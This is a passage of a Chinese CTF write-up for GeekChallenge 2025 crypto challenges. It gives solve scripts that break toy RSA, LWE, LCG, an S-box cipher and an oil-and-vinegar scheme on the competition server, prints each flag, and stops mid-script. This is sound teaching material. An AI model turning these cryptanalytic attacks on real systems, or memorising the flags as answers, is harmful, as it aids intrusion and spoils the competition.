**附件：ezrsa.zip**

![GeekChallenge 原稿截图 118](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image119.jpeg)![GeekChallenge 原稿截图 119](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image117.jpeg)![GeekChallenge 原稿截图 120](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image118.jpeg)累了，让AI嗦一下

``` text
SYC{y0u_sh0u1d_learn_a_l0t_a0bout_LLL}
```


原图的 `n`、`c_inner` 和 `p_m` 长整数在右侧被截断，需要从题目数据补齐。

```python
from Crypto.Util.number import *
from math import floor

n = ...
c_inner = ...
inner = 44972
e = 65537
p_m = ...

for m in range(0, 256):
    p = p_m + m
    if isPrime(p):
        if n % p == 0:
            q = n // p
            if isPrime(q):
                print('[+] Found p, q')
                print('p =', p)
                print('q =', q)
                break

phi = (p - 1) * (q - 1)
d = inverse(e, phi)
c = c_inner + inner
m_flag = pow(c, d, n)
flag = long_to_bytes(m_flag)
print('\n[+] FLAG =', flag.decode())
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image119.png" alt="GeekChallenge 原稿截图 121">
</details>


#### ez_lwe

**Alice说bob的音响放的摇滚乐全身噪音,bob不服气,表示我的noise维持在同一水平,这是一种和谐和美妙**

![GeekChallenge 原稿截图 122](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image120.png)![GeekChallenge 原稿截图 123](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image121.png)**附件:lwe.py**


截图中的 `b_val`、`A_val` 和 `CC` 数据横向截断，下列位置需填入题目完整数据。代码使用 Python 调用 SageMath。

```python
from sage.all import *
from Crypto.Util.number import long_to_bytes

b_val = ...
A_val = ...
p = 15444306518755915379
CC = ...
n, m = 48, 60
L_bound, R_bound = 5900, 6000
avg_shift = (L_bound + R_bound) // 2

b_vec = vector(ZZ, b_val)
b_shifted = vector(ZZ, [(x - avg_shift) for x in b_val])
A_mat_gp = matrix(GF(p), A_val)
A_mat_ZZ = matrix(ZZ, m, n)
for r in range(m):
    for c in range(n):
        A_mat_ZZ[r, c] = int(A_val[r][c])

latt = matrix(ZZ, m + n + 1, m + 1)
for i in range(m):
    latt[i, i] = p
for i in range(n):
    for j in range(m):
        latt[m + i, j] = A_mat_ZZ[j, i]
for i in range(m):
    latt[m + n, i] = -b_shifted[i]
latt[m + n, m] = 1

print('开始 LLL 规约...')
reduced_basis = latt.LLL()
print('LLL 完成。寻找解...')
s_recovered = None
for row in reduced_basis:
    last_val = row[m]
    if abs(last_val) == 1:
        sign = last_val
        possible_e_centered = [-sign * x for x in row[:m]]
        possible_e = [x + avg_shift for x in possible_e_centered]
        is_valid = True
        for err in possible_e:
            if not (L_bound <= err <= R_bound):
                is_valid = False
                break
        if is_valid:
            print('找到合法的误差向量 e！')
            e_vec = vector(GF(p), possible_e)
            target_b = vector(GF(p), b_val) - e_vec
            try:
                s_recovered = A_mat_gp.solve_right(target_b)
                break
            except ValueError:
                continue

if s_recovered:
    print('成功恢复 s！')
    S = [int(x) for x in s_recovered]
    Key = 1
    for i in range(10):
        Key *= S[i]
    M_int = int(CC) ^ int(Key)
    try:
        flag = long_to_bytes(M_int)
        print('Flag:', flag)
    except Exception as e:
        print('解码 Flag 失败，可能是 Key 计算错误或 S 恢复错误。', e)
        print('M_int:', M_int)
else:
    print('未找到解。')
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image122.png" alt="GeekChallenge 原稿截图 124">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image123.png" alt="GeekChallenge 原稿截图 125">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image124.png" alt="GeekChallenge 原稿截图 126">
</details>


``` text
SYC{fuck_It_to0_n0s1y_I_wanna_to_slee_121p1p_s1hit1}
```


**批评一下，flag怎么还骂人呢**

被搞了很久的是，sage自动转.sage.py的时候^变成\*\*了，卡了好久。这个bug得记住

#### Hensel

**想到魔法部来吗？先偷偷把“速速变大”咒学会哦！**

**附件：hensel.zip**

梳理一下加密过程

$$\mathbf{s₀\  = \ seed}$$

$$\mathbf{sᵢ\  = \ a\  \times \ sᵢ₋₁\ mod\ }\mathbf{2}^{\mathbf{256}}\mathbf{,\ i\  \geq \ 1}$$

$$\mathbf{pⱼ\  = \ (sₖ\ \|\ sₖ₊₁\ \|\ sₖ₊₂\ \|\ sₖ₊₃)₁₀}$$

$$\mathbf{\ \ \  = \ sₖ\  \times \ }\mathbf{2}^{\mathbf{768}}\mathbf{\  + \ sₖ₊₁\  \times}\mathbf{2}^{\mathbf{512}}\mathbf{\  + \ sₖ₊₂\  \times \ }\mathbf{2}^{\mathbf{256}}\mathbf{\  + \ sₖ₊₃}$$

验证条件：

1.  $bit\_ length(\mathbf{p}_{\mathbf{j}})\  = \ 1024$

2.  $\mathbf{p}_{\mathbf{j}}\  \in \ \mathbb{P}$

若不满足，废弃此数

设成功生成的四个素数为** **$\mathbf{p}_{\mathbf{0,}}\mathbf{p}_{\mathbf{1}}\mathbf{,}\mathbf{p}_{\mathbf{2}}\mathbf{,}\mathbf{p}_{\mathbf{3}}$

$$\mathbf{n\  = \ }\prod_{}^{}\mathbf{p}_{\mathbf{j}}\mathbf{,\ j = 0\ to\ 3}$$

$$\mathbf{\varphi(n)\  =}\prod_{}^{}{\mathbf{(}\mathbf{p}}_{\mathbf{j}}\mathbf{- 1),\ j =}0\ to\ 3$$

$$\mathbf{e\  = \ }65537$$

$$\mathbf{m\  = \ bytes\_ to\_ long(flag)}$$

$$\mathbf{c\  \equiv \ }\mathbf{m}^{\mathbf{e}}\mathbf{\ (mod\ n)}$$

输出$\mathbf{(n,e,c,a)}$

注意到线性同余生成器$\mathbf{LCG}$

有如下关系：

$$\mathbf{p}_{\mathbf{j}} \equiv \mathbf{s}_{\mathbf{k}_{\mathbf{j}}}\mathbf{(mod\ }2^{256}\mathbf{)}$$

其中$\mathbf{s}_{\mathbf{k}_{\mathbf{j}}}$是生成$\mathbf{p}_{\mathbf{j}}$的时候$\mathbf{LCG}$的初状态

$$\mathbf{n\  = \ }\prod_{}^{}\mathbf{p}_{\mathbf{j}}$$

则***\***

$$\mathbf{n} \equiv \mathbf{\ }\prod_{}^{}\mathbf{p}_{\mathbf{j}} \equiv \prod_{}^{}\mathbf{s}_{\mathbf{k}_{\mathbf{j}}}\mathbf{(mod\ }2^{256}\mathbf{)}$$

关键在于

设生成四个素数过程中总共经历了$\ \mathbf{K}$次失败尝试，则状态索引关系为：

$$\mathbf{k}_{\mathbf{0}}\mathbf{\  = \ }0$$

$$\mathbf{k}_{\mathbf{1}}\mathbf{\  = \ }4\mathbf{\  + \ }4\mathbf{f}_{\mathbf{1}}$$

$$\mathbf{k}_{\mathbf{2}}\mathbf{= \ }8\mathbf{\  + \ }4\mathbf{f}_{\mathbf{1}}\mathbf{+ \ }4\mathbf{f}_{\mathbf{2}}\mathbf{\ \ }$$

$$\mathbf{k}_{\mathbf{3}}\mathbf{\  = \ }12\mathbf{\  + \ }4\mathbf{f}_{\mathbf{1}}\mathbf{\  + \ }4\mathbf{f}_{\mathbf{2}}\mathbf{\ \  + \ }4\mathbf{f}_{\mathbf{3}}\mathbf{\ }$$

其中$\mathbf{f}_{\mathbf{i}}$是生成第$\mathbf{i}$个素数时的失败次数。

又根据同余的线性性，$\mathbf{s}_{\mathbf{k}}\mathbf{= \ }\mathbf{a}^{\mathbf{k}}\mathbf{\  \times \ seed\ mod\ }2²⁵⁶$

$$\mathbf{n\  \equiv \ }\mathbf{s}_{\mathbf{k}_{\mathbf{0}}}\mathbf{\times}\mathbf{s}_{\mathbf{k}_{\mathbf{1}}}\mathbf{\  \times}\mathbf{s}_{\mathbf{k}_{\mathbf{2}}}\mathbf{\  \times \ }\mathbf{s}_{\mathbf{k}_{\mathbf{3}}}\mathbf{\ (mod\ }2^{256}\mathbf{\ )}$$

$$\mathbf{\ \  \equiv \ }\mathbf{a}^{\mathbf{24}}\mathbf{\  \times}\mathbf{a}^{\mathbf{4(3}\mathbf{f}_{\mathbf{1}}\mathbf{+ 2}\mathbf{f}_{\mathbf{2}}\mathbf{+}\mathbf{f}_{\mathbf{3}}\mathbf{)}}\mathbf{\times \ }\mathbf{seed}^{\mathbf{4}}\mathbf{\ (mod\ }2^{256}\mathbf{)}$$

$$\mathbf{\equiv \ }\mathbf{a}^{\mathbf{24}}\mathbf{\  \times}\mathbf{a}^{\mathbf{4K}}\mathbf{\times \ }\mathbf{seed}^{\mathbf{4}}\mathbf{\ (mod\ }2^{256}\mathbf{)}$$

$$\mathbf{seed}^{\mathbf{4}}\mathbf{\equiv n \times}\mathbf{a}^{\mathbf{- (24 + 4K)}}\mathbf{(mod\ }2^{256}\mathbf{)}$$

可以通过两次开平方求解

利用$\mathbf{Hensel}$定理的牛顿迭代法求解$\mathbf{seed}$，

$$\mathbf{x}_{\mathbf{n + 1}}\mathbf{\  \equiv \ }\mathbf{x}_{\mathbf{n}}\mathbf{- \ f(}\mathbf{x}_{\mathbf{n}}\mathbf{)/f'(}\mathbf{x}_{\mathbf{n}}\mathbf{)\  \equiv \ (}\mathbf{x}_{\mathbf{n}}\mathbf{\  + \ a/}\mathbf{x}_{\mathbf{n}}\mathbf{)/}2\mathbf{\ (mod\ }pᵏ⁺¹\mathbf{)}$$


原图的 `n`、`c`、`a` 在右侧被截断，需从题目数据补齐。

```python
from Crypto.Util.number import *
import gmpy2

n = ...
e = 65537
c = ...
a = ...


class Function:
    def __init__(self, seed, a, m):
        self.seed = seed
        self.a = a
        self.m = m

    def generate(self):
        self.seed = (self.a * self.seed) % self.m
        return self.seed


def solve_sqrt_mod_2k(val, k):
    val = int(val)
    k = int(k)
    if val % 2 == 0:
        return []
    if val % 8 != 1:
        return []
    x = 1
    modulus = 1 << k
    mask = modulus - 1
    for _ in range(10):
        try:
            inv_x = pow(x, -1, modulus)
        except:
            return []
        step = x + val * inv_x
        x = step // 2
        x &= mask
    roots = set()
    m = modulus
    r1 = x
    r2 = (m - x) % m
    r3 = (x + m//2) % m
    r4 = (m - x + m//2) % m
    roots.update([r1, r2, r3, r4])
    return list(roots)


def is_prime(n, k=10):
    return gmpy2.is_prime(n, k)


def nbits(n):
    return n.bit_length()


def check_candidate(seed_candidate, e, n, c, a):
    """检查候选 seed 是否正确"""
    func = Function(seed_candidate, a, 1 << 256)
    primes = []
    limit_attempts = 20000
    count = 0
    while len(primes) < 4:
        p = 0
        for i in range(4):
            p <<= 256
            p |= func.generate()
        count += 1
        if count > limit_attempts:
            return False
        if nbits(p) != 1024:
            continue
        if not is_prime(p):
            continue
        primes.append(p)

    product = 1
    for p in primes:
        product *= p
    if product == n:
        print(f'\n[+] Seed found: {seed_candidate}')
        print(f'[+] Primes: {primes}')
        phi = 1
        for p in primes:
            phi *= (p - 1)
        d = pow(e, -1, phi)
        m_int = pow(c, d, n)
        try:
            flag = long_to_bytes(m_int)
            print(f'[+] Flag: {flag.decode()}')
            return True
        except Exception as e:
            print(f'[+] Decrypted m (int): {m_int}')
            print(f'[!] Decode error: {e}')
            return True
    return False


def solve():
    print('[*] Start searching for seed (Range: 0 - 100000)...')
    m_mod = 1 << 256
    try:
        a_inv = pow(a, -1, m_mod)
    except:
        print("[-] Error: 'a' is not invertible.")
        return
    a_inv_4 = pow(a_inv, 4, m_mod)
    current_rhs = n % m_mod
    roots_found_count = 0
    for K in range(100001):
        ys = solve_sqrt_mod_2k(current_rhs, 256)
        for y in ys:
            ss = solve_sqrt_mod_2k(y, 256)
            for s in ss:
                roots_found_count += 1
                if roots_found_count % 5000 == 0:
                    print(f'[Debug] Found {roots_found_count} math roots (last at K={K})...')
                if nbits(s) == 256 and is_prime(s):
                    print(f'[!] Candidate prime seed found at K={K}: {s}')
                    if check_candidate(s, e, n, c, a):
                        print('[+] Success!')
                        return
        current_rhs = (current_rhs * a_inv_4) % m_mod
        if K % 2000 == 0 and K > 0:
            print(f'[*] Checked K = {K}')
    print('[-] Seed not found in the given range.')


if __name__ == '__main__':
    solve()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image125.png" alt="GeekChallenge 原稿截图 127">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image126.png" alt="GeekChallenge 原稿截图 128">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image127.png" alt="GeekChallenge 原稿截图 129">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image128.png" alt="GeekChallenge 原稿截图 130">
</details>

再进行正向验证是否得到$\mathbf{n}$


``` text
SYC{ras3_t0_h1gh3r_power5}
```

#### EZ_LCG

**What would you do in real life if you wanted to read a file but it was encrypted?**

**附件：lcg_encrypted.7z**

附件加密不知<span class="mark">何意味</span>？不过后来给了密码crypto

![GeekChallenge 原稿截图 131](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image129.png)![GeekChallenge 原稿截图 132](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image130.png)![GeekChallenge 原稿截图 133](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image131.png)


以下是原稿在 SageMath 环境中的脚本主体；先填入 `data.txt` 的题目参数。

```python
from Crypto.Util.number import long_to_bytes, inverse

# 在已载入 SageMath 的环境中运行，并填入 data.txt 中的参数。


def solve():
    print('[-] Step 1: Recovering m1...')
    q = 0x10001
    p_lwe = 257
    V = VectorSpace(GF(q), 64)
    S_vec = V(S)
    A_vec = V(A)
    dot_val = A_vec * S_vec
    diff = (b - int(dot_val)) % q
    if diff > q // 2:
        diff -= q
    m1 = diff % p_lwe
    print(f'[+] Recovered m1: {m1}')

    print('[-] Step 2: Recovering s[4] using Lattice...')
    mat = Matrix(ZZ, [[1, h_key], [0, p_key]])
    target = vector(ZZ, [0, c_key])
    M_weight = p_key
    L_svp = Matrix(ZZ, [
        [1, h_key, 0],
        [0, p_key, 0],
        [0, -c_key, M_weight],
    ])
    reduced_L = L_svp.LLL()
    s4 = None
    for row in reduced_L:
        if abs(row[2]) == M_weight:
            potential_s4 = -row[1]
            if potential_s4 < 0:
                potential_s4 = -potential_s4
                pass
            s4_cand = abs(row[1])
            if s4_cand < p_key:
                s4 = s4_cand
                break
    if s4 is None:
        print('[!] Failed to recover s[4]')
        return
    print(f'[+] Recovered s[4]: {s4}')

    print('[-] Step 3: Breaking LCG...')
    s5 = s5_enc + m1
    states = [s1, s2, s3, s4, s5]
    diffs = [states[i+1] - states[i] for i in range(4)]
    val1 = diffs[1]**2 - diffs[0]*diffs[2]
    val2 = diffs[2]**2 - diffs[1]*diffs[3]
    n = gcd(val1, val2)
    while n > 1 and not is_prime(n):
        break
    print(f'[+] Recovered n: {n}')

    t0 = states[1] - states[0]
    t1 = states[2] - states[1]
    a = (t1 * inverse(t0, n)) % n
    b = (states[1] - a * states[0]) % n
    print(f'[+] Recovered a: {a}')
    print(f'[+] Recovered b: {b}')
    m_rec = ((states[0] - b) * inverse(a, n)) % n
    flag = long_to_bytes(m_rec)
    print(f'\n[*] Flag: {flag}')


solve()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image132.png" alt="GeekChallenge 原稿截图 134">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image133.png" alt="GeekChallenge 原稿截图 135">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image134.png" alt="GeekChallenge 原稿截图 136">
</details>


``` text
SYC{when_meet_LLL_W1th_Lc0}
```


### Week 4

#### SBOX-revenge

**能帮我恢复一下吗**

**附件：task.py**

**选择明文攻击 (CPA)**。由于 P 置换是线性的（针对位操作），且已知 P 和 S 盒，我们可以对公式进行逆变换：

$$C = P\left( S\left( M \oplus K_{1} \right) \right) \oplus K_{2}$$

对两边应用逆置换$P^{- 1}$（注意 P 是位置换，对异或运算满足分配律）：

$$P^{- 1}(C) = S\left( M \oplus K_{1} \right) \oplus P^{- 1}\left( K_{2} \right)$$

令$C' = P^{- 1}(C)$，$K_{2}' = P^{- 1}(K_{2})$，公式变为：

$$C' = S\left( M \oplus K_{1} \right) \oplus K_{2}$$

由于 S 盒是逐字节操作的，上述公式可以拆解为 16 个独立的字节方程。对于第$i$个字节：

$$C_{i}' = S(M_{i} \oplus K_{1,i}) \oplus K_{2,i}'$$


```python
from pwn import *
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad
from Crypto.Util.number import long_to_bytes
import ast

HOST = 'geek.ctfplus.cn'
PORT = 32735
P = [10, 21, 40, 84, 41, 11, 60, 110, 83, 17, 36, 125, 112, 4, 19, 64, 53, 34, 73, 113,
     108, 57, 103, 8, 12, 58, 27, 117, 51, 126, 47, 111, 14, 99, 116, 25, 30, 1, 37,
     54, 67, 44, 88, 96, 76, 123, 7, 22, 65, 20, 118, 94, 95, 18, 50, 6, 61, 102, 49,
     86, 38, 62, 9, 43, 71, 127, 32, 104, 100, 59, 29, 0, 79, 31, 89, 105, 121, 39,
     75, 91, 114, 2, 81, 28, 97, 106, 3, 24, 87, 80, 93, 120, 66, 5, 72, 101, 23, 56,
     92, 98, 119, 78, 63, 124, 15, 42, 16, 35, 115, 122, 90, 52, 82, 46, 48, 107, 70,
     69, 33, 55, 45, 26, 74, 109, 13, 85, 77, 68]
S_BOX = [186, 99, 226, 183, 75, 20, 152, 193, 4, 205, 38, 2, 9, 189, 3, 19, 89, 28, 228,
         44, 225, 12, 0, 142, 30, 59, 54, 247, 138, 60, 137, 211, 153, 70, 109, 101,
         130, 27, 252, 234, 77, 241, 132, 49, 46, 190, 214, 115, 184, 122, 199, 76,
         103, 111, 182, 240, 31, 166, 48, 85, 11, 114, 171, 78, 230, 80, 15, 93, 239,
         191, 176, 249, 179, 244, 45, 150, 125, 106, 1, 55, 50, 42, 26, 82, 33, 235,
         135, 91, 22, 217, 128, 127, 254, 216, 221, 156, 104, 36, 229, 79, 227, 117,
         136, 215, 72, 24, 202, 200, 147, 43, 158, 223, 236, 92, 112, 175, 35, 168,
         96, 98, 248, 110, 58, 160, 218, 102, 74, 40, 208, 165, 159, 172, 123, 155,
         178, 149, 177, 34, 154, 198, 185, 88, 64, 170, 207, 139, 162, 140, 144, 90,
         194, 169, 6, 108, 237, 203, 81, 95, 201, 68, 16, 107, 174, 94, 105, 173, 157,
         246, 148, 163, 220, 126, 23, 253, 164, 65, 143, 52, 181, 51, 84, 197, 21, 187,
         113, 224, 63, 195, 32, 53, 151, 243, 250, 73, 120, 39, 134, 251, 188, 233, 87,
         56, 118, 222, 161, 10, 133, 141, 232, 69, 238, 145, 29, 119, 57, 196, 14, 242,
         131, 167, 37, 13, 255, 71, 83, 209, 100, 219, 245, 210, 66, 129, 204, 146, 86,
         17, 212, 192, 231, 47, 206, 62, 61, 67, 18, 124, 8, 41, 97, 116, 25, 5, 7, 213,
         121, 180]


def int_to_bin_128bit(T):
    return format(T, '0128b')


def bin_to_int_128bit(b):
    return int(b, 2)


def generate_inv_P(P):
    INP = [0] * 128
    for i in range(128):
        INP[P[i] % 128] = i
    return INP


INP = generate_inv_P(P)


def P_inv_ex(T):
    bin_T = int_to_bin_128bit(T)
    permuted_bin = ['0'] * 128
    for i in range(128):
        permuted_bin[i] = bin_T[INP[i] % 128]
    permuted_int = bin_to_int_128bit(''.join(permuted_bin))
    return permuted_int


def int_to_byte_array_le(n):
    return [(n >> (8 * i)) & 0xFF for i in range(16)]


def solve():
    context.log_level = 'info'
    io = remote(HOST, PORT)
    io.recvuntil(b'Cipher=')
    cipher_line = io.recvline().strip()
    cipher_bytes = ast.literal_eval(cipher_line.decode())
    io.recvuntil(b'IV=')
    iv_line = io.recvline().strip()
    iv_bytes = ast.literal_eval(iv_line.decode())
    log.info(f'Cipher: {cipher_bytes.hex()}')
    log.info(f'IV: {iv_bytes.hex()}')

    payloads = []
    for i in range(32):
        payloads.append(bytes([33 + i] * 16))
    data_pairs = []
    log.info('Collecting data pairs...')
    for m_bytes in payloads:
        io.recvuntil(b'please Input M')
        io.sendline(m_bytes)
        io.recvuntil(b'M=')
        io.recvline()
        io.recvuntil(b'C=')
        c_line = io.recvline().strip()
        c_int = int(c_line)
        data_pairs.append((m_bytes, c_int))
    io.close()

    log.info('Recovering Key1...')
    recovered_key_bytes = [0] * 16
    for byte_idx in range(16):
        candidates = []
        for k_cand in range(256):
            valid = True
            m0 = data_pairs[0][0]
            c0 = data_pairs[0][1]
            c0_prime = P_inv_ex(c0)
            c0_prime_bytes = int_to_byte_array_le(c0_prime)
            expected_k2_prime = S_BOX[m0[byte_idx] ^ k_cand] ^ c0_prime_bytes[byte_idx]
            for m, c in data_pairs[1:]:
                c_prime = P_inv_ex(c)
                c_prime_bytes = int_to_byte_array_le(c_prime)
                calc_k2_prime = S_BOX[m[byte_idx] ^ k_cand] ^ c_prime_bytes[byte_idx]
                if calc_k2_prime != expected_k2_prime:
                    valid = False
                    break
            if valid:
                candidates.append(k_cand)
        if len(candidates) == 1:
            recovered_key_bytes[byte_idx] = candidates[0]
        else:
            log.error(f'Failed to uniquely identify byte {byte_idx}. Candidates: {candidates}')
            return

    key_int = 0
    for i in range(16):
        key_int |= (recovered_key_bytes[i] << (8 * i))
    key_bytes = long_to_bytes(key_int)
    log.info(f'Recovered Key1 (int): {key_int}')
    log.info(f'Recovered Key1 (bytes): {key_bytes.hex()}')
    try:
        cipher = AES.new(key_bytes, AES.MODE_CBC, iv_bytes)
        plaintext = unpad(cipher.decrypt(cipher_bytes), AES.block_size)
        log.success(f'Flag: {plaintext.decode()}')
    except Exception as e:
        log.error(f'Decryption failed: {e}')


if __name__ == '__main__':
    solve()
```

<details class="wp-source-screenshot">
<summary>查看原始截图</summary>
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image135.png" alt="GeekChallenge 原稿截图 137">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image136.png" alt="GeekChallenge 原稿截图 138">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image137.png" alt="GeekChallenge 原稿截图 139">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image138.png" alt="GeekChallenge 原稿截图 140">
<img src="/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image140.png" alt="GeekChallenge 原稿截图 142">
</details>


![GeekChallenge 原稿截图 141](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image139.png)


``` text
SYC{this_is_new_gys_flag_oioioio}
```

#### 虎皮青椒

**醋加太多啦！你可以让它重新变好吃吗？🔥🍋🌶️🍽️**

**附件：server.py**

![GeekChallenge 原稿截图 143](/images/wp-drafts/GeekChallenge2025-wp-Cha-god-molmol/image141.png)


```python
from sage.all import *
from pwn import remote, context, log, process
import socket
import time

HOST = 'geek.ctfplus.cn'
PORT = 30172
context.log_level = 'debug'


def solve():
    start_time = time.time()
    log.info('=== 开始攻击 ===')
    try:
        log.info(f'尝试连接到 {HOST}:{PORT}')
        io = remote(HOST, PORT)
        log.success('连接成功！')
    except Exception as e:
        print(f'[-] Connection failed: {e}')
        return

    try:
        log.info('步骤1: 读取初始参数...')
        line = io.recvline().strip().decode()
        log.debug(f'接收到的参数行: {line}')
        if not line:
            log.error('Received empty parameters.')
            return
        parts = line.split()
        if len(parts) != 4:
            log.error(f'Unexpected parameter format: {line}')
            return
        q, n, m, beta = map(int, parts)
        log.info(f'解析参数: q={q}, n={n}, m={m}, beta={beta}')
        F = GF(q)
        log.debug(f'创建有限域 GF({q})')

        log.info('步骤2: 读取公钥矩阵...')
        pans = []
        for i in range(m):
            header = io.recvline().strip().decode()
            log.debug(f'读取 {header}')
            rows = []
            for j in range(n):
                line_data = io.recvline().strip().decode()
                rows.append(list(map(int, line_data.split())))
                if j % 10 == 0:
                    log.debug(f'PAN {i}: 已读取 {j+1}/{n} 行')
            pan_matrix = Matrix(F, n, n, rows)
            pans.append(pan_matrix)
            log.debug(f'PAN {i} 矩阵构建完成，形状: {pan_matrix.dimensions()}')
        log.success(f'成功加载 {len(pans)} 个公钥矩阵')

        log.info('步骤3: 读取混合向量...')
        line = io.recvline().strip().decode()
        log.debug(f'混合向量头部: {line}')
        if 'CHOPPED' not in line:
            log.error('Protocol mismatch: expected CHOPPED')
            return
        num_mixed = int(line.split()[1])
        log.info(f'需要读取 {num_mixed} 个混合向量')
        mixed_vecs = []
        for i in range(num_mixed):
            if i % 100 == 0:
                log.debug(f'已读取 {i}/{num_mixed} 个混合向量')
            v_data = io.recvline().strip().split()
            v = list(map(int, v_data))
            mixed_vecs.append(vector(F, v))
        log.success(f'成功加载 {len(mixed_vecs)} 个混合向量')

        log.info('步骤4: 读取目标向量...')
        flavor_header = io.recvline().strip().decode()
        log.debug(f'目标向量头部: {flavor_header}')
        target_data = io.recvline().strip().split()
        target_flavor = list(map(int, target_data))
        log.info(f'目标向量: {target_flavor[:5]}... (共 {len(target_flavor)} 个元素)')
        serve_line = io.recvline().strip().decode()
        log.debug(f'等待输入标记: {serve_line}')

        attack_start = time.time()
        log.info('=== 开始核心攻击算法 ===')
        log.info('步骤1: 识别泄漏的油向量...')
        found_oil = []
        P0 = pans[0]
        P1 = pans[1] if m > 1 else pans[0]
        log.debug('使用前两个矩阵进行快速筛选')
        check_count = 0
        for i, v in enumerate(mixed_vecs):
            if i % 500 == 0:
                log.debug(f'检查油向量进度: {i}/{len(mixed_vecs)}')
            if (v * P0 * v) == 0:
                if (v * P1 * v) == 0:
                    is_oil = True
                    for k in range(2, min(m, 10)):
                        if (v * pans[k] * v) != 0:
                            is_oil = False
                            break
                    if is_oil:
                        found_oil.append(v)
                        log.debug(f'在索引 {i} 找到油向量，当前总数: {len(found_oil)}')
                        if len(found_oil) >= m * 2:
                            log.info('已找到足够多的油向量，提前停止搜索')
                            break
            check_count = i + 1
        log.success(f'检查了 {check_count} 个向量，找到 {len(found_oil)} 个油向量')
        if len(found_oil) == 0:
            log.error('没有找到任何油向量！退出。')
            return

        log.info('步骤2: 计算交集核 K...')
        constraints = []
        log.info(f'为 {len(found_oil)} 个油向量和 {len(pans)} 个矩阵生成约束...')
        constraint_count = 0
        for o_idx, o in enumerate(found_oil):
            if o_idx % 10 == 0:
                log.debug(f'处理油向量 {o_idx}/{len(found_oil)}')
            for p_idx, P in enumerate(pans):
                row = o * P
                constraints.append(row)
                constraint_count += 1
        log.debug(f'生成了 {constraint_count} 个约束条件')
        log.info('构建约束矩阵...')
        M_constraints = Matrix(F, constraints)
        log.debug(f'约束矩阵维度: {M_constraints.dimensions()}')
        log.info('计算右核...')
        K = M_constraints.right_kernel()
        log.info(f'K 的维度: {K.dimension()}')
        if K.dimension() == 0:
            log.error('K 维度为 0，出现问题。')
            return
        B_K = K.basis_matrix()
        log.debug(f'基矩阵维度: {B_K.dimensions()}')

        log.info('步骤3: 缩减公钥并恢复完整油空间...')
        log.info('投影公钥矩阵到 K 空间...')
        reduced_pans = []
        for i, P in enumerate(pans):
            reduced_P = B_K * P * B_K.transpose()
            reduced_pans.append(reduced_P)
            log.debug(f'缩减矩阵 {i} 完成，新维度: {reduced_P.dimensions()}')
        log.info('恢复油空间...')
        full_oil_space = VectorSpace(F, n).subspace(found_oil)
        log.info(f'初始油空间维度: {full_oil_space.dimension()}')
        log.info('通过核空间扩展油空间...')
        for idx, Q in enumerate(reduced_pans):
            log.debug(f'处理缩减矩阵 {idx}...')
            kern_local = Q.right_kernel()
            log.debug(f'矩阵 {idx} 的核维度: {kern_local.dimension()}')
            new_vectors = 0
            for v_local in kern_local.basis():
                v_global = v_local * B_K
                if v_global not in full_oil_space:
                    full_oil_space += VectorSpace(F, n).subspace([v_global])
                    new_vectors += 1
            if new_vectors > 0:
                log.debug(f'从矩阵 {idx} 添加了 {new_vectors} 个新向量，当前油空间维度: {full_oil_space.dimension()}')
            if full_oil_space.dimension() == m:
                log.success(f'完全恢复油空间！维度: {m}')
                break
            elif full_oil_space.dimension() > m:
                log.warning(f'油空间维度超过预期: {full_oil_space.dimension()} > {m}')
        log.info(f'最终恢复的油空间维度: {full_oil_space.dimension()}')
        if full_oil_space.dimension() < m:
            log.warning('无法恢复完整的油空间，尝试使用部分空间继续...')
        B_oil = full_oil_space.basis_matrix()
        log.debug(f'油空间基矩阵维度: {B_oil.dimensions()}')

        log.info('步骤4: 使用线性化求解...')
        max_attempts = 20
        log.info(f'最多尝试 {max_attempts} 次求解')
        for attempt in range(max_attempts):
            log.debug(f'尝试 #{attempt + 1}')
            v_fixed = vector(F, [F.random_element() for _ in range(n)])
            log.debug('生成随机固定向量完成')
            sys_rows = []
            sys_vals = []
            for k in range(m):
                P = pans[k]
                target = target_flavor[k]
                val = target - (v_fixed * P * v_fixed)
                row = 2 * v_fixed * P * B_oil.transpose()
                sys_rows.append(row)
                sys_vals.append(val)
            Mat_sys = Matrix(F, sys_rows)
            Vec_vals = vector(F, sys_vals)
            log.debug(f'线性系统矩阵维度: {Mat_sys.dimensions()}')
            try:
                log.debug('求解线性系统...')
                x_sol = Mat_sys.solve_right(Vec_vals)
                log.debug('线性系统求解成功')
                dish = v_fixed + x_sol * B_oil
                log.success(f'在第 {attempt+1} 次尝试中成功构造解！')

                log.info('验证解的正确性...')
                is_valid = True
                failed_indices = []
                for k in range(m):
                    actual = dish * pans[k] * dish
                    expected = target_flavor[k]
                    if actual != expected:
                        is_valid = False
                        failed_indices.append((k, actual, expected))
